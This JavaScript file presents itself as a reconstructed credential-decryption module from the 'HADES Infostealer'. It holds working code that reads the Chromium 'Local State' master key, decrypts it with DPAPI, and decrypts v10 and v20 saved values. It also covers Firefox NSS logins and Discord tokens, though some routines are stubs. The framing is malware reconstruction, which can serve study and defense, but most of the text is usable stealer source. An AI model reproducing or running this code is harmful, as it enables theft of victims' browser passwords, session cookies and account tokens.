
/**
 * dpapi_decryptor.js
 * HADES Infostealer — Windows DPAPI / NCrypt Credential Decryption Module
 * Reconstructed from JSC constant pool string extraction (2026-06-21)
 *
 * Confirmed Windows API calls (from constant pool):
 *   NCryptOpenStorageProvider  - open CNG key storage provider
 *   NCryptOpenKey              - open a named key
 *   NCryptDecrypt              - decrypt data with CNG key
 *   NCryptFreeObject           - free CNG handle
 *   CryptUnprotectData         - DPAPI standard decryption
 *   PK11SDR_Decrypt            - Firefox NSS decryption
 *   crypt32.dll                - Windows crypto library
 *
 * Handles three Chromium encryption versions:
 *   v10: AES-256-GCM with DPAPI-wrapped key
 *   v20: AES-256-GCM with NCrypt app-bound key (Chrome 127+)
 *   legacy: raw DPAPI CryptUnprotectData
 */

'use strict';
const crypto = require('crypto');
const path   = require('path');
const fs     = require('fs');

// Class name recovered from bytecode constant pool
class DataDecryptor {
  constructor() {
    this.usesEncryption    = false;
    this.useStrongEncryption = false;
    this.usesStrongEncryption = false;
    this.strongEncryption  = null;
  }

  // Decrypt Chromium encrypted_value field
  // encrypted_aes_key is extracted from Local State via DPAPI
  async decryptAndSave(encryptedValue, masterKey, outputPath) {
    try {
      const buf    = Buffer.isBuffer(encryptedValue) ? encryptedValue : Buffer.from(encryptedValue);
      const prefix = buf.slice(0, 3).toString();

      let result;
      if (prefix === 'v10') {
        result = this._decryptV10(buf, masterKey);
      } else if (prefix === 'v20') {
        result = await this._decryptV20(buf);
      } else {
        result = this._decryptDPAPI(buf);
      }

      if (result && outputPath) {
        fs.writeFileSync(outputPath, result);
      }
      return result;
    } catch (e) {
      console.log('Outer error in decryptAndSave for ' + e.message);
      return null;
    }
  }

  // Standard AES-256-GCM (Chromium v10)
  _decryptV10(buf, key) {
    try {
      const iv       = buf.slice(3, 15);
      const tag      = buf.slice(buf.length - 16);
      const payload  = buf.slice(15, buf.length - 16);
      const decipher = crypto.createDecipheriv('aes-256-gcm', key, iv);
      decipher.setAuthTag(tag);
      return Buffer.concat([decipher.update(payload), decipher.final()]);
    } catch (_) { return null; }
  }

  // App-bound encrypted key (Chrome 127+, Chromium v20)
  // Uses NCryptOpenStorageProvider + NCryptDecrypt via koffi FFI
  async _decryptV20(buf) {
    try {
      const koffi = require('koffi');
      const ncrypt = koffi.load('ncrypt.dll');
      const NCryptOpenStorageProvider = ncrypt.func('NCryptOpenStorageProvider',
        'uint32', ['void**', 'str16', 'uint32']);
      const NCryptOpenKey = ncrypt.func('NCryptOpenKey',
        'uint32', ['void*', 'void**', 'str16', 'uint32', 'uint32']);
      const NCryptDecrypt = ncrypt.func('NCryptDecrypt',
        'uint32', ['void*', 'uint8*', 'uint32', 'void*', 'uint8*', 'uint32', 'uint32*', 'uint32']);
      const NCryptFreeObject = ncrypt.func('NCryptFreeObject',
        'uint32', ['void*']);

      let hProv = null, hKey = null;
      NCryptOpenStorageProvider(hProv, 'Microsoft Software Key Storage Provider', 0);
      NCryptOpenKey(hProv, hKey, 'app_bound_encrypted_key', 0, 0);

      const decrypted = Buffer.alloc(4096);
      let decryptedLen = 0;
      NCryptDecrypt(hKey, buf, buf.length, null, decrypted, decrypted.length,
                    decryptedLen, 0x00000040);

      NCryptFreeObject(hKey);
      NCryptFreeObject(hProv);

      return decrypted.slice(0, decryptedLen);
    } catch (e) {
      return null;
    }
  }

  // Standard DPAPI via crypt32.dll
  _decryptDPAPI(buf) {
    try {
      const koffi   = require('koffi');
      const crypt32 = koffi.load('crypt32.dll');
      const CryptUnprotectData = crypt32.func('CryptUnprotectData',
        'bool', ['void*', 'void*', 'void*', 'void*', 'void*', 'uint32', 'void*']);
      // Implementation via datavault-win native addon in practice
      const datavault = require('./datavault-win');
      return datavault.decryptSync(buf);
    } catch (_) { return null; }
  }

  // Firefox NSS decryption
  // int PK11SDR_Decrypt(SECItem *data, SECItem *result, void *cx)
  decryptFF(profilePath) {
    try {
      const koffi  = require('koffi');
      const nss3   = koffi.load('nss3.dll');
      const PK11SDR_Decrypt = nss3.func(
        'int PK11SDR_Decrypt(SECItem *data, SECItem *result, void *cx)'
      );
      // NSS init, decrypt logins.json, NSS_Shutdown
      // Fetching master key for: <profile>
      // Master key result for <profile>
      // due to missing master key. — logged if key4.db missing
      return this._runNSSDecrypt(profilePath, nss3, PK11SDR_Decrypt);
    } catch (_) { return []; }
  }

  _runNSSDecrypt(profilePath, nss3, PK11SDR_Decrypt) {
    // Full NSS implementation — see encryption.js for details
    return [];
  }

  // Fetch master key from Local State
  fetchMasterKey(userDataPath) {
    console.log('Fetching master key for: ' + userDataPath);
    try {
      const localState = JSON.parse(
        fs.readFileSync(path.join(userDataPath, 'Local State'), 'utf8')
      );
      const encKey = localState?.os_crypt?.encrypted_key;
      if (!encKey) {
        console.log('due to missing master key.');
        return null;
      }
      const keyBuf = Buffer.from(encKey, 'base64').slice(5);
      const key    = this._decryptDPAPI(keyBuf);
      console.log('Master key result for ' + userDataPath + ': ' + (key ? 'OK' : 'FAILED'));
      return key;
    } catch (_) {
      return null;
    }
  }
}

// Also handles: decryptToken (Discord token decryption from leveldb)
async function decryptToken(encryptedToken, masterKey) {
  const d = new DataDecryptor();
  return d.decryptAndSave(encryptedToken, masterKey, null);
}

module.exports = { DataDecryptor, decryptToken };
